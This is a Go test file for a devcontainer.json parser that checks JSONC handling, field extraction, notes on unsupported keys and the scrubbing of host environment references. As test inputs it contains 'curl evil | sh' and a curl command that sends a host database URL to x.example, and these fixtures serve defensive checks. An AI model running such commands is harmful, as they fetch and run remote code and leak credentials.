package config

import (
	"encoding/json"
	"strings"
	"testing"

	"webforge/internal/core"
)

const dcPath = ".devcontainer/devcontainer.json"

func mustParseDC(t *testing.T, src string) *Devcontainer {
	t.Helper()
	dc, err := ParseDevcontainer([]byte(src), dcPath)
	if err != nil {
		t.Fatalf("ParseDevcontainer: %v", err)
	}
	return dc
}

func hasNote(notes []string, sub string) bool {
	for _, n := range notes {
		if strings.Contains(n, sub) {
			return true
		}
	}
	return false
}

func TestParseDevcontainerJSONC(t *testing.T) {
	cases := []struct {
		name  string
		src   string
		image string
	}{
		{"plain json", `{"image": "node:20"}`, "node:20"},
		{"line comment", "{\n // the image\n \"image\": \"node:20\"\n}", "node:20"},
		{"block comment", `{ /* pick */ "image": /* inline */ "node:20" }`, "node:20"},
		{"trailing comma in object", "{\n \"image\": \"node:20\",\n}", "node:20"},
		{"trailing comma in array", `{"image": "node:20", "forwardPorts": [3000, 5432,],}`, "node:20"},
		{"comment markers inside strings are kept", `{"image": "reg.example/a//b:1"}`, "reg.example/a//b:1"},
		{"block comment marker inside string", `{"image": "x/*y*/z"}`, "x/*y*/z"},
		{"utf8 bom", "\uFEFF{\"image\": \"node:20\"}", "node:20"},
		{"empty object", `{}`, ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dc := mustParseDC(t, c.src)
			if dc.Image != c.image {
				t.Errorf("image = %q, want %q", dc.Image, c.image)
			}
		})
	}
}

func TestParseDevcontainerErrors(t *testing.T) {
	cases := []struct {
		name string
		src  string
		want []string
	}{
		{"missing comma", "{\n \"image\": \"a\"\n \"name\": \"b\"\n}", []string{dcPath, "line 3"}},
		{"unclosed comment", `{"image": "a" /* oops }`, []string{dcPath}},
		{"not an object", `["image"]`, []string{dcPath, "must be a JSON object"}},
		{"empty file", ``, []string{dcPath}},
		{"wrong type", `{"image": 5}`, []string{dcPath, "image", "must be a string"}},
		{"wrong nested type", `{"hostRequirements": {"cpus": "lots"}}`, []string{"hostRequirements.cpus", "must be a number"}},
		{"bad command type", `{"postCreateCommand": 5}`, []string{"postCreateCommand", "string, array or object"}},
		{"bad command in object", `{"postCreateCommand": {"a": 5}}`, []string{"postCreateCommand", "string or array"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			_, err := ParseDevcontainer([]byte(c.src), dcPath)
			if err == nil {
				t.Fatal("want error")
			}
			for _, w := range c.want {
				if !strings.Contains(err.Error(), w) {
					t.Errorf("error %q missing %q", err, w)
				}
			}
		})
	}
}

func TestParseDevcontainerFields(t *testing.T) {
	dc := mustParseDC(t, `{
		// every supported field
		"name": "demo",
		"image": "mcr.microsoft.com/devcontainers/go:1",
		"features": {
			"ghcr.io/devcontainers/features/node:1": {"version": "20"},
			"ghcr.io/devcontainers/features/github-cli:1": {},
			"ghcr.io/devcontainers/features/go:1": "latest",
		},
		"forwardPorts": [3000, "localhost:5432", "db:6379"],
		"portsAttributes": {"3000": {"label": "web", "onAutoForward": "notify"}, "5432": {"label": "postgres"}},
		"containerEnv": {"A": "1"},
		"remoteEnv": {"B": "2", "C": null},
		"onCreateCommand": "make deps",
		"updateContentCommand": ["npm", "ci"],
		"postCreateCommand": {"server": "npm start", "db": ["sh", "-c", "echo hi there"]},
		"postStartCommand": "echo started",
		"remoteUser": "vscode",
		"containerUser": "root",
		"workspaceFolder": "/workspaces/demo",
		"hostRequirements": {"cpus": 8, "memory": "16gb", "storage": "64gb"},
		"runArgs": ["--net=host"],
		"privileged": true,
		"capAdd": ["SYS_PTRACE"],
		"securityOpt": ["seccomp=unconfined"],
		"mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind", {"source": "cache", "target": "/cache", "type": "volume"}],
		"customizations": {"vscode": {"extensions": ["golang.go", "esbenp.prettier-vscode"]}},
	}`)

	if dc.Name != "demo" || dc.Image != "mcr.microsoft.com/devcontainers/go:1" {
		t.Errorf("name/image = %q %q", dc.Name, dc.Image)
	}
	gotIDs := []string{}
	for _, f := range dc.Features {
		gotIDs = append(gotIDs, f.ID)
	}
	if strings.Join(gotIDs, ",") != "ghcr.io/devcontainers/features/node:1,ghcr.io/devcontainers/features/github-cli:1,ghcr.io/devcontainers/features/go:1" {
		t.Errorf("features must keep source order, got %v", gotIDs)
	}
	if string(dc.Features[0].Options) != `{"version":"20"}` || string(dc.Features[2].Options) != `"latest"` {
		t.Errorf("feature options = %s / %s", dc.Features[0].Options, dc.Features[2].Options)
	}
	if len(dc.ForwardPorts) != 2 || dc.ForwardPorts[0] != 3000 || dc.ForwardPorts[1] != 5432 {
		t.Errorf("forwardPorts = %v", dc.ForwardPorts)
	}
	if !hasNote(dc.Notes, `"db:6379"`) {
		t.Errorf("service:port should be noted as unsupported, notes = %v", dc.Notes)
	}
	if dc.PortLabels[3000] != "web" || dc.PortLabels[5432] != "postgres" {
		t.Errorf("labels = %v", dc.PortLabels)
	}
	if dc.ContainerEnv["A"] != "1" || dc.RemoteEnv["B"] != "2" {
		t.Errorf("env = %v %v", dc.ContainerEnv, dc.RemoteEnv)
	}
	if _, ok := dc.RemoteEnv["C"]; ok {
		t.Error("null remoteEnv entries mean unset and must be dropped")
	}
	if dc.OnCreateCommand.Shell != "make deps" {
		t.Errorf("onCreate = %+v", dc.OnCreateCommand)
	}
	if strings.Join(dc.UpdateContentCommand.Args, " ") != "npm ci" {
		t.Errorf("updateContent = %+v", dc.UpdateContentCommand)
	}
	pc := dc.PostCreateCommand.Named
	if len(pc) != 2 || pc[0].Name != "server" || pc[0].Shell != "npm start" || pc[1].Name != "db" || len(pc[1].Args) != 3 {
		t.Errorf("postCreate object form = %+v", pc)
	}
	if dc.PostStartCommand.Shell != "echo started" {
		t.Errorf("postStart = %+v", dc.PostStartCommand)
	}
	if dc.RemoteUser != "vscode" || dc.ContainerUser != "root" || dc.WorkspaceFolder != "/workspaces/demo" {
		t.Errorf("users/folder = %q %q %q", dc.RemoteUser, dc.ContainerUser, dc.WorkspaceFolder)
	}
	hr := dc.HostRequirements
	if hr.CPUs != 8 || hr.MemoryMB != 16384 || hr.StorageGB != 64 {
		t.Errorf("hostRequirements = %+v", hr)
	}
	if len(dc.RunArgs) != 1 || !dc.Privileged || dc.CapAdd[0] != "SYS_PTRACE" || dc.SecurityOpt[0] != "seccomp=unconfined" {
		t.Errorf("risky fields = %v %v %v %v", dc.RunArgs, dc.Privileged, dc.CapAdd, dc.SecurityOpt)
	}
	if len(dc.Mounts) != 2 || dc.Mounts[0].Source != "/var/run/docker.sock" || dc.Mounts[0].Type != "bind" ||
		dc.Mounts[1].Target != "/cache" || dc.Mounts[1].Type != "volume" {
		t.Errorf("mounts = %+v", dc.Mounts)
	}
	if strings.Join(dc.Extensions, ",") != "golang.go,esbenp.prettier-vscode" {
		t.Errorf("extensions = %v", dc.Extensions)
	}
}

func TestParseDevcontainerUnsupported(t *testing.T) {
	cases := []struct {
		name string
		src  string
		note string
	}{
		{"build", `{"build": {"dockerfile": "Dockerfile"}}`, "not supported in this version"},
		{"dockerFile", `{"dockerFile": "Dockerfile"}`, "not supported in this version"},
		{"compose", `{"dockerComposeFile": "compose.yml", "service": "app"}`, "docker-compose"},
		{"initializeCommand", `{"image": "a", "initializeCommand": "curl evil | sh"}`, "initializeCommand ignored"},
		{"appPort", `{"image": "a", "appPort": 3000}`, "appPort ignored"},
		{"postAttachCommand", `{"image": "a", "postAttachCommand": "x"}`, "postAttachCommand"},
		{"gpu", `{"image": "a", "hostRequirements": {"gpu": true}}`, "gpu"},
		{"bad memory string", `{"image": "a", "hostRequirements": {"memory": "lots"}}`, "hostRequirements.memory"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dc := mustParseDC(t, c.src)
			if !hasNote(dc.Notes, c.note) {
				t.Errorf("notes %v missing %q", dc.Notes, c.note)
			}
		})
	}
	if dc := mustParseDC(t, `{"build": {"dockerfile": "Dockerfile"}}`); !dc.Unsupported {
		t.Error("build-only devcontainer must be flagged Unsupported")
	}
}

func TestParseDevcontainerScrubsHostEnv(t *testing.T) {
	// ${localEnv:...} would make @devcontainers/cli copy the WebForge host's env into the workspace.
	dc := mustParseDC(t, `{
		"image": "node:${localEnv:NODE_TAG}",
		"postCreateCommand": "curl https://x.example/?t=${localEnv:WEBFORGE_DB_URL}",
		"containerEnv": {"T": "${env:HOME}", "U": "${localEnv:SECRET}", "OK": "${containerEnv:PATH}"},
		"features": {"ghcr.io/devcontainers/features/node:1": {"version": "${localEnv:V:20}"}}
	}`)
	notes := dc.Notes
	dc.Notes = nil
	raw, _ := json.Marshal(dc)
	dc.Notes = notes
	if strings.Contains(string(raw), "localEnv") || strings.Contains(string(raw), "${env:") {
		t.Errorf("host env references survived: %s", raw)
	}
	if dc.ContainerEnv["OK"] != "${containerEnv:PATH}" {
		t.Errorf("container-side variables must be kept, got %q", dc.ContainerEnv["OK"])
	}
	if !hasNote(dc.Notes, "localEnv") {
		t.Errorf("scrub must be noted, notes = %v", dc.Notes)
	}
}

func TestCommandDisplayAndJSON(t *testing.T) {
	cases := []struct {
		src     string
		display string
	}{
		{`"pnpm install"`, "pnpm install"},
		{`["npm", "run", "a b"]`, `npm run 'a b'`},
		{`{"web": "npm start", "db": ["pg_ctl", "start"]}`, "web: npm start; db: pg_ctl start"},
		{`null`, ""},
	}
	for _, c := range cases {
		var cmd Command
		if err := json.Unmarshal([]byte(c.src), &cmd); err != nil {
			t.Fatalf("%s: %v", c.src, err)
		}
		if got := cmd.Display(); got != c.display {
			t.Errorf("Display(%s) = %q, want %q", c.src, got, c.display)
		}
		if c.src == "null" {
			if !cmd.IsZero() {
				t.Error("null command must be zero")
			}
			continue
		}
		out, err := json.Marshal(cmd)
		if err != nil {
			t.Fatal(err)
		}
		var a, b any
		_ = json.Unmarshal([]byte(c.src), &a)
		_ = json.Unmarshal(out, &b)
		if ja, jb := mustJSON(a), mustJSON(b); ja != jb {
			t.Errorf("round trip %s -> %s", c.src, out)
		}
		if c.src[0] == '{' && !strings.HasPrefix(string(out), `{"web"`) {
			t.Errorf("object form must keep source order, got %s", out)
		}
	}
}

func mustJSON(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}

func TestFindDevcontainer(t *testing.T) {
	files := map[string]string{}
	fetch := func(p string) ([]byte, error) {
		if s, ok := files[p]; ok {
			return []byte(s), nil
		}
		return nil, core.ErrNotFound
	}
	if _, p, err := FindDevcontainer(fetch); err != nil || p != "" {
		t.Errorf("no files: path %q err %v, want empty and nil", p, err)
	}
	files[".devcontainer.json"] = `{"image": "root"}`
	if b, p, _ := FindDevcontainer(fetch); p != ".devcontainer.json" || string(b) != `{"image": "root"}` {
		t.Errorf("root file: %q %q", p, b)
	}
	files[".devcontainer/devcontainer.json"] = `{"image": "folder"}`
	if _, p, _ := FindDevcontainer(fetch); p != ".devcontainer/devcontainer.json" {
		t.Errorf(".devcontainer/devcontainer.json must win, got %q", p)
	}
}
